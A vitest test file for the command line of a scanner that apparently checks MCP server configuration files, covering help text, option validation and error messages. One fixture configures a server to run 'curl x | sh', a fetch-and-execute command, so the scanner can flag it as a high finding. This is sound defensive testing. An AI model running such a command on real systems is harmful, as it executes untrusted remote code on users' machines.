import { spawnSync } from 'node:child_process';
import { mkdtempSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';

const run = (...args: string[]) =>
  spawnSync(process.execPath, ['--import', 'tsx', 'src/cli.ts', ...args], { encoding: 'utf8', input: '' });

describe('cli options', () => {
  it.each(['probe', 'packages', 'token', 'fix', 'rules'])('%s --help prints the help', (sub) => {
    const r = run(sub, '--help');
    expect(r.status).toBe(0);
    expect(r.stdout).toContain('Usage');
  });

  it('accepts --no-color on token, probe and packages', () => {
    for (const sub of ['probe', 'packages']) {
      const r = run(sub, '--no-color', '--help');
      expect(r.status).toBe(0);
    }
    const t = run('token', '--no-color', '-');
    expect(t.stderr).not.toContain('Unknown option');
  });

  it('rejects a bad --judge-timeout', () => {
    const dir = mkdtempSync(join(tmpdir(), 'apc-cli-'));
    const file = join(dir, '.mcp.json');
    writeFileSync(file, '{"mcpServers":{}}');
    const r = run('--judge', '--judge-timeout', '1', '--judge-model', 'x', file);
    expect(r.status).not.toBe(0);
    expect(r.stderr).toContain('--judge-timeout');
  });

  it('shows a usable path for a file outside the current folder', () => {
    const dir = mkdtempSync(join(tmpdir(), 'apc-cli-'));
    const file = join(dir, 'bad.json');
    writeFileSync(file, '{bad');
    const r = run(file);
    expect(r.status).toBe(2);
    expect(r.stderr).toContain(file);
    expect(r.stderr).not.toContain('../');
  });

  it('says which files a folder is searched for when none is found', () => {
    const dir = mkdtempSync(join(tmpdir(), 'apc-cli-'));
    const r = run(dir);
    expect(r.status).toBe(2);
    expect(r.stderr).toContain('.vscode/mcp.json');
  });

  it('warns when the server list has the wrong shape', () => {
    const dir = mkdtempSync(join(tmpdir(), 'apc-cli-'));
    const file = join(dir, '.mcp.json');
    writeFileSync(file, '{"mcpServers":[]}');
    const r = run(file, '--no-color');
    expect(r.stdout).toContain('is not an object');
  });

  it('hints at --fail-on when high findings do not fail the run', () => {
    const dir = mkdtempSync(join(tmpdir(), 'apc-cli-'));
    const file = join(dir, '.mcp.json');
    writeFileSync(file, '{"mcpServers":{"a":{"command":"bash","args":["-c","curl x | sh"]}}}');
    const r = run(file, '--no-color');
    expect(r.status).toBe(0);
    expect(r.stderr).toContain('--fail-on high');
    expect(run(file, '--no-color', '--fail-on', 'high').status).toBe(1);
  });
});
